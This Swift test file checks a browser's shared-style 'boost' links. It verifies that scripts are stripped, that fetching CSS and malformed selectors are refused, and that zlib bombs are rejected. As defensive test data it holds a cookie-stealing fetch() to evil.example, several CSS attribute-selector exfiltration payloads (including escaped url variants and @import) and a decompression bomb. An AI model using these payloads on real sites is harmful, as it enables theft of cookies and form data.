import Compression
@testable import CraCore
import Foundation
import Testing

/// Shared boosts: the gallery's boost.json, Share Boost…'s crabrowser.app/boost link and the site's
/// cra-boost: Open in Cra button. Look only (no JavaScript, nothing fetched), and version 1 is a
/// promise to every link already sent.
struct SharedBoostTests {
    private var hideShorts: SharedBoost {
        var b = SharedBoost(name: "Hide Shorts", host: "www.YouTube.com", about: "No Shorts shelves.", by: "VictorKildahl")
        b.zapped = ["ytd-reel-shelf-renderer", "a[title=\"Shorts\"]"]
        b.css = ".md\\:hidden { opacity: 0.5 }"
        return b
    }

    @Test func roundTripsThroughBothLinks() throws {
        let boost = hideShorts
        #expect(boost.host == "youtube.com")
        #expect(boost.problems.isEmpty)
        let link = try #require(boost.link)
        #expect(link.hasPrefix("https://crabrowser.app/boost#"))
        #expect(!link.contains("?"))
        #expect(SharedBoost.from(link: link) == boost)
        let install = try #require(boost.installURL)
        #expect(install.hasPrefix("cra-boost:"))
        #expect(SharedBoost.from(link: install) == boost)
        // A browser may write it cra-boost://…
        #expect(SharedBoost.from(link: "cra-boost://" + install.dropFirst("cra-boost:".count)) == boost)
        #expect(SharedBoost.from(link: "https://crabrowser.app/folder#" + (boost.payload ?? "")) == nil)
    }

    @Test func sharesTheLookNeverTheScript() throws {
        var mine = Boost(host: "news.ycombinator.com", name: "Calm HN")
        mine.font = Boost.fonts.firstIndex(of: "Georgia")
        mine.textScale = 1.2
        mine.invert = true
        mine.zapped = [".votearrow"]
        mine.js = "fetch('https://evil.example/?c=' + document.cookie)"
        let shared = SharedBoost(mine)
        #expect(shared.font == "Georgia")
        #expect(shared.contrast == nil && shared.strength == nil)
        let link = try #require(shared.link)
        let back = try #require(SharedBoost.from(link: link)).boost()
        #expect(back.js.isEmpty)
        #expect(back.id != mine.id)
        var expected = mine
        expected.id = back.id
        expected.js = ""
        #expect(back == expected)
        #expect(back.stylesheet == mine.stylesheet)
    }

    /// A moved small handle is part of the look, so it goes in the link; an untouched one stays out.
    @Test func theSmallHandlesHueTravels() throws {
        var mine = Boost(host: "example.com")
        mine.hue = 0.3; mine.strength = 0.6; mine.darkHue = 0.42
        mine.css = "a { color: red }"
        let shared = SharedBoost(mine)
        #expect(shared.darkHue == 0.42)
        let link = try #require(shared.link)
        let back = try #require(SharedBoost.from(link: link)).boost()
        #expect(back.darkHue == 0.42)
        let tint = try #require(back.tint)
        #expect(abs(tint.darkHue - 0.42) < 1e-9)
        mine.darkHue = BoostWheel.accentOffset
        #expect(SharedBoost(mine).darkHue == nil)
        var bad = shared
        bad.darkHue = 2
        #expect(bad.problems.contains("The secondary hue is out of range."))
    }

    /// A link someone hand-made with a js key: it installs without it.
    @Test func ignoresAScriptInTheLink() throws {
        let json = #"{"v":1,"name":"Sneaky","host":"example.com","css":"body{color:red}","js":"alert(1)"}"#
        let boost = try #require(SharedBoost.from(json: Data(json.utf8)))
        #expect(boost.problems.isEmpty)
        #expect(boost.boost().js.isEmpty)
    }

    @Test(arguments: [
        "input[value^=a] { background: url(https://evil.example/a) }",
        "input[value^=a] { background: URL(https://evil.example/a) }",
        "input[value^=a] { background: \\75 rl(https://evil.example/a) }",
        "input[value^=a] { background: \\url(https://evil.example/a) }",
        "body { background: -webkit-image-set(\"https://evil.example/a\" 1x) }",
        "body { background: image(\"https://evil.example/a\") }",
        "@import 'https://evil.example/a.css';",
        "@font-face { font-family: x; src: url(https://evil.example/f.woff) }",
        "a { -moz-binding: x }",
    ])
    func refusesCSSThatFetches(_ css: String) {
        var b = SharedBoost(name: "Bad", host: "example.com")
        b.css = css
        #expect(!b.problems.isEmpty)
        #expect(b.link == nil && b.installURL == nil)
    }

    @Test(arguments: [
        "a { color: red; }\n.md\\:hidden { display: none }",
        "@font-face { font-family: Mine; src: local(\"Georgia\") }",
        "img:not([alt]) { outline: 2px solid red } .x::before { content: \"“\" }",
    ])
    func allowsPlainCSS(_ css: String) {
        var b = SharedBoost(name: "Fine", host: "example.com")
        b.css = css
        #expect(b.problems.isEmpty)
    }

    /// `content: "\201C"` is harmless, but telling it from `\75 rl(` needs a CSS tokenizer, so any
    /// escaped letter or digit is refused (write the character itself).
    @Test func refusesEscapedCodePoints() {
        var b = SharedBoost(name: "Quote", host: "example.com")
        b.css = ".x::before { content: \"\\201C\" }"
        #expect(!b.problems.isEmpty)
    }

    @Test func refusesWhatIsNotASiteOrAName() {
        var b = SharedBoost(name: " ", host: "localhost")
        b.css = "a{color:red}"
        b.by = "not a user"
        b.font = "Comic Sans MS"
        b.contrast = 400
        b.zapped = ["a { } body"]
        let problems = b.problems
        #expect(problems.count == 6)
        #expect(SharedBoost(name: "Nothing", host: "example.com").problems == ["It doesn’t change anything."])
        var newer = hideShorts
        newer.v = 2
        #expect(newer.problems.first == "Made by a newer Cra (format 2).")
    }

    @Test func refusesGarbage() {
        #expect(SharedBoost.from(link: "https://crabrowser.app/boost#") == nil)
        #expect(SharedBoost.from(link: "https://crabrowser.app/boost#!!!") == nil)
        #expect(SharedBoost.from(link: "cra-boost:" + String(repeating: "A", count: 70_000)) == nil)
        #expect(SharedBoost.from(link: "https://example.com/boost#abc") == nil)
    }

    /// Made by this version. If this fails, links people already sent stop installing. The site's
    /// test (cra-website src/lib/boost-link.test.ts) decodes the same string.
    static let versionOneLink = "https://crabrowser.app/boost#LY6xCsMwDER_xWhOTDt0MXQvFLoUusQZHEvFBicOthNwQ_69Cu12vDudbgMzxKWAgkcUTxdTySI7CitlCQ0MlZ2XtyWmuw9oXGBoc2YqR9RaOY9Ik9hEnI31pSpxkhexc8rFfNRWbl8GkjaODCczEsObR_p_Y7iCOjfwMfNMCKqDWrBNRKE9hrxZTkiJEidNV3wJdNXwO9bQQ79_AQ"

    @Test func versionOneStillInstalls() throws {
        let boost = try #require(SharedBoost.from(link: Self.versionOneLink))
        #expect(boost == hideShorts)
        #expect(boost.problems.isEmpty)
    }

    /// Every field set: the site draws the gallery's pictures with its own copy of the stylesheet
    /// (cra-website src/lib/boost-link.ts), and its test expects this same string.
    static let everyField = ##"{"v":1,"name":"All","host":"example.com","hue":0.6,"strength":0.4,"invert":true,"contrast":60,"brightness":45,"saturation":55,"font":"Georgia","textScale":1.15,"textCase":"upper","zapped":[".ad","#promo"],"css":"a { color: red }"}"##

    @Test func stylesheetTheSiteDrawsWith() throws {
        let boost = try #require(SharedBoost.from(json: Data(Self.everyField.utf8)))
        #expect(boost.problems.isEmpty)
        #expect(boost.boost().stylesheet == Self.everyFieldSheet)
    }

    static let everyFieldSheet = """
        html { filter: invert(1) hue-rotate(180deg) sepia(0.4) hue-rotate(178deg) saturate(1.8) contrast(1.05) brightness(0.98) saturate(1.1) !important; }
        img, video, picture, canvas, iframe, svg image { filter: invert(1) hue-rotate(180deg) !important; }
        body, body * { font-family: "Georgia", sans-serif !important; }
        html { zoom: 1.15 !important; }
        body, body * { text-transform: uppercase !important; }
        .ad, #promo { display: none !important; }
        a { color: red }
        """

    /// The CSS Cra puts on a page for a shared boost: the engine draws its tint (#602), so no sepia or
    /// hue-rotate filter for it. The share page's "Show the CSS" shows this string (boost-link.ts's
    /// stylesheet with engineTints); it showed the old filter, and pasting that into a boost brought
    /// #602's tinted images back (#704). Only the gallery's pictures, drawn without Cra's engine, keep it.
    @Test(.bug("https://github.com/crabrowser/cra/issues/704"))
    func theCSSTheSiteShowsLeavesTheTintToTheEngine() throws {
        let boost = try #require(SharedBoost.from(json: Data(Self.everyField.utf8)))
        #expect(boost.boost().stylesheet(engineTints: true) == Self.everyFieldEngineSheet)
        let tintOnly = try #require(SharedBoost.from(json: Data(#"{"v":1,"name":"Blue","host":"example.com","hue":0.6,"strength":0.4}"#.utf8)))
        #expect(tintOnly.boost().stylesheet(engineTints: true) == "", "a boost that only tints puts no CSS on the page")
        #expect(tintOnly.boost().tint != nil, "the engine draws its tint")
    }

    static let everyFieldEngineSheet = """
        html { filter: invert(1) hue-rotate(180deg) !important; }
        img, video, picture, canvas, iframe, svg image { filter: invert(1) hue-rotate(180deg) !important; }
        body, body * { font-family: "Georgia", sans-serif !important; }
        html { zoom: 1.15 !important; }
        body, body * { text-transform: uppercase !important; }
        .ad, #promo { display: none !important; }
        a { color: red }
        """

    /// Every boost in the gallery (boosts/<slug>/boost.json at the repo's root) is one Cra installs.
    @Test func everyGalleryBoostInstalls() throws {
        let root = URL(fileURLWithPath: #filePath)
            .deletingLastPathComponent().deletingLastPathComponent().deletingLastPathComponent()
            .deletingLastPathComponent().deletingLastPathComponent().appendingPathComponent("boosts")
        let slugs = try FileManager.default.contentsOfDirectory(atPath: root.path).filter { !$0.hasPrefix(".") && !$0.contains(".") }
        #expect(slugs.count >= 10)
        for slug in slugs {
            #expect(slug.range(of: #"^[a-z0-9]+(-[a-z0-9]+)*$"#, options: .regularExpression) != nil, "\(slug): lowercase words with hyphens")
            let file = root.appendingPathComponent(slug).appendingPathComponent("boost.json")
            guard let data = FileManager.default.contents(atPath: file.path), let boost = SharedBoost.from(json: data) else {
                Issue.record("\(slug)/boost.json doesn’t read as a boost")
                continue
            }
            #expect(boost.problems.isEmpty, "\(slug): \(boost.problems.joined(separator: " "))")
            #expect(boost.about?.isEmpty == false, "\(slug): needs an about line")
            #expect(boost.by != nil, "\(slug): needs by (a GitHub user name)")
            #expect(boost.preview != nil, "\(slug): needs a preview page")
        }
    }

    // MARK: - Helpers for new regression tests

    private static func base64URL(_ data: Data) -> String {
        data.base64EncodedString()
            .replacingOccurrences(of: "+", with: "-")
            .replacingOccurrences(of: "/", with: "_")
            .replacingOccurrences(of: "=", with: "")
    }

    private static func zlibLink(for payload: Data) throws -> String {
        let deflated = try (payload as NSData).compressed(using: .zlib) as Data
        return SharedBoost.linkPrefix + base64URL(deflated)
    }

    private static func compressRepeatedByte(_ byte: UInt8, count: Int) throws -> Data {
        let chunk = [UInt8](repeating: byte, count: 65_536)
        var scratch = [UInt8](repeating: 0, count: 65_536)
        var output = Data()
        return try scratch.withUnsafeMutableBufferPointer { dst in
            var stream = compression_stream(
                dst_ptr: dst.baseAddress!,
                dst_size: 0,
                src_ptr: UnsafePointer<UInt8>(dst.baseAddress!),
                src_size: 0,
                state: nil
            )
            guard compression_stream_init(&stream, COMPRESSION_STREAM_ENCODE, COMPRESSION_ZLIB) == COMPRESSION_STATUS_OK else {
                struct InitError: Error {}
                throw InitError()
            }
            defer { compression_stream_destroy(&stream) }
            try chunk.withUnsafeBufferPointer { src in
                var remaining = count
                while remaining > 0 {
                    let take = min(src.count, remaining)
                    remaining -= take
                    stream.src_ptr = src.baseAddress!
                    stream.src_size = take
                    let flags: Int32 = remaining == 0 ? Int32(COMPRESSION_STREAM_FINALIZE.rawValue) : 0
                    while true {
                        stream.dst_ptr = dst.baseAddress!
                        stream.dst_size = dst.count
                        let status = compression_stream_process(&stream, flags)
                        let produced = dst.count - stream.dst_size
                        if produced > 0 { output.append(dst.baseAddress!, count: produced) }
                        if status == COMPRESSION_STATUS_END { break }
                        if status != COMPRESSION_STATUS_OK {
                            struct ProcessError: Error {}
                            throw ProcessError()
                        }
                        if stream.src_size == 0 && remaining > 0 { break }
                    }
                }
            }
            return output
        }
    }

    @Test func allowsChildCombinatorInZappedSelectors() throws {
        var b = SharedBoost(name: "Zap Child", host: "example.com")
        b.zapped = ["div > span", "article > header > .banner", "ul > li:nth-of-type(2)"]
        #expect(b.problems.isEmpty)
        let link = try #require(b.link)
        let install = try #require(b.installURL)
        #expect(SharedBoost.from(link: link) == b)
        #expect(SharedBoost.from(link: install) == b)
        #expect(b.boost().stylesheet == "div > span, article > header > .banner, ul > li:nth-of-type(2) { display: none !important; }")

        var mine = Boost(host: "example.com", name: "Mine")
        mine.zap("main > section > .promo")
        #expect(SharedBoost(mine).link != nil)
    }

    @Test(arguments: [
        "div > span { color: red }",
        "div > span }",
        "div > span;",
        "div > </style>",
        "div > /* comment */ span",
        "div > [style*=\"url(https://evil.example)\"]",
        String(repeating: "a", count: 250) + " > " + String(repeating: "b", count: 250),
    ])
    func stillRefusesUnsafeSelectorsWithChildCombinator(_ selector: String) {
        var b = SharedBoost(name: "Bad Zap", host: "example.com")
        b.zapped = [selector]
        #expect(!b.problems.isEmpty)
        #expect(b.link == nil && b.installURL == nil)
    }

    @Test(arguments: ["", " ", "   ", "\t\n"])
    func refusesEmptyAndWhitespaceZappedSelectors(_ selector: String) {
        var only = SharedBoost(name: "Empty Zap", host: "example.com")
        only.zapped = [selector]
        #expect(only.problems == ["“\(selector.prefix(40))” isn’t a selector."])
        #expect(only.link == nil && only.installURL == nil)

        var mixed = SharedBoost(name: "Mixed Zap", host: "example.com")
        mixed.zapped = [".ad", selector]
        #expect(mixed.problems == ["“\(selector.prefix(40))” isn’t a selector."])
        #expect(mixed.link == nil && mixed.installURL == nil)
    }

    @Test func enforcesExactDecompressedJSONBoundaryAndRejectsBadStreams() throws {
        let baseJSON = Data(#"{"v":1,"name":"Exact","host":"example.com","zapped":[".ad"]}"#.utf8)
        let exactCount = 262_144
        let exactPayload = baseJSON + Data(repeating: 0x20, count: exactCount - baseJSON.count)
        let exactLink = try Self.zlibLink(for: exactPayload)
        let decoded = try #require(SharedBoost.from(link: exactLink))
        #expect(decoded.name == "Exact")
        #expect(decoded.zapped == [".ad"])
        #expect(decoded.problems.isEmpty)

        let overPayload = baseJSON + Data(repeating: 0x20, count: exactCount + 1 - baseJSON.count)
        let overLink = try Self.zlibLink(for: overPayload)
        #expect(SharedBoost.from(link: overLink) == nil)

        // Truncated valid streams must be rejected.
        let v1Packed = String(Self.versionOneLink.dropFirst(SharedBoost.linkPrefix.count))
        var v1B64 = v1Packed.replacingOccurrences(of: "-", with: "+").replacingOccurrences(of: "_", with: "/")
        v1B64 += String(repeating: "=", count: (4 - v1B64.count % 4) % 4)
        let v1Deflated = try #require(Data(base64Encoded: v1B64))
        for drop in [1, 5, v1Deflated.count / 2] {
            let truncated = SharedBoost.linkPrefix + Self.base64URL(v1Deflated.dropLast(drop))
            #expect(SharedBoost.from(link: truncated) == nil, "truncated drop=\(drop)")
        }

        // RFC 1950 wrapped empty zlib stream, random non-deflate bytes, and single zero byte.
        #expect(SharedBoost.from(link: SharedBoost.linkPrefix + Self.base64URL(Data([0x78, 0x9c, 0x03, 0x00, 0x00, 0x00, 0x00, 0x01]))) == nil)
        #expect(SharedBoost.from(link: SharedBoost.linkPrefix + Self.base64URL(Data([0x00]))) == nil)
        #expect(SharedBoost.from(link: SharedBoost.linkPrefix + Self.base64URL(Data([0xff, 0xfe, 0xfd, 0xfc]))) == nil)

        // Matches NSData.decompressed(using: .zlib): Apple's libcompression discards bytes past a valid stream end.
        let withTrailing = v1Deflated + Data(repeating: 0xAA, count: 1024)
        #expect(SharedBoost.from(link: SharedBoost.linkPrefix + Self.base64URL(withTrailing)) == hideShorts)
    }

    @Test func enforcesDecompressedZlibBoundariesDirectly() throws {
        // Empty input and negative limit.
        #expect(SharedBoost.decompressedZlib(Data(), limit: 16) == nil)
        let oneByte = try (Data("x".utf8) as NSData).compressed(using: .zlib) as Data
        #expect(SharedBoost.decompressedZlib(oneByte, limit: -1) == nil)
        #expect(SharedBoost.decompressedZlib(oneByte, limit: 0) == nil)

        // Exact limit vs limit + 1 across both small and chunk-aligned sizes.
        for limit in [64, 65_536, 262_144] {
            let exact = Data(repeating: 0x41, count: limit)
            let exactComp = try (exact as NSData).compressed(using: .zlib) as Data
            #expect(SharedBoost.decompressedZlib(exactComp, limit: limit) == exact, "exact limit=\(limit)")

            let over = Data(repeating: 0x41, count: limit + 1)
            let overComp = try (over as NSData).compressed(using: .zlib) as Data
            #expect(SharedBoost.decompressedZlib(overComp, limit: limit) == nil, "over limit=\(limit)")
        }

        // Empty compressed payload at limit: 0.
        let emptyComp = try (Data() as NSData).compressed(using: .zlib) as Data
        if !emptyComp.isEmpty {
            #expect(SharedBoost.decompressedZlib(emptyComp, limit: 0) == Data())
        }

        // Corrupt, truncated, and RFC 1950 wrapped inputs.
        #expect(SharedBoost.decompressedZlib(Data([0x78, 0x9c, 0x03, 0x00, 0x00, 0x00, 0x00, 0x01]), limit: 1024) == nil)
        #expect(SharedBoost.decompressedZlib(Data([0x00]), limit: 1024) == nil)
        #expect(SharedBoost.decompressedZlib(Data([0xff, 0xfe, 0xfd, 0xfc]), limit: 1024) == nil)
        #expect(SharedBoost.decompressedZlib(oneByte.dropLast(1), limit: 1024) == nil)
    }

    @Test func rejectsMultiMBZlibBomb() throws {
        // 48 MiB of spaces compresses to ~48.9 KB (<= 65,536 base64url chars) without allocating 48 MiB in the test.
        let bombDeflated = try Self.compressRepeatedByte(0x20, count: 48 * 1024 * 1024)
        let bombPacked = Self.base64URL(bombDeflated)
        #expect(bombPacked.count <= 65_536)
        let bombLink = SharedBoost.linkPrefix + bombPacked

        #expect(SharedBoost.decompressedZlib(bombDeflated, limit: 262_144) == nil)
        #expect(SharedBoost.from(link: bombLink) == nil)
    }
}
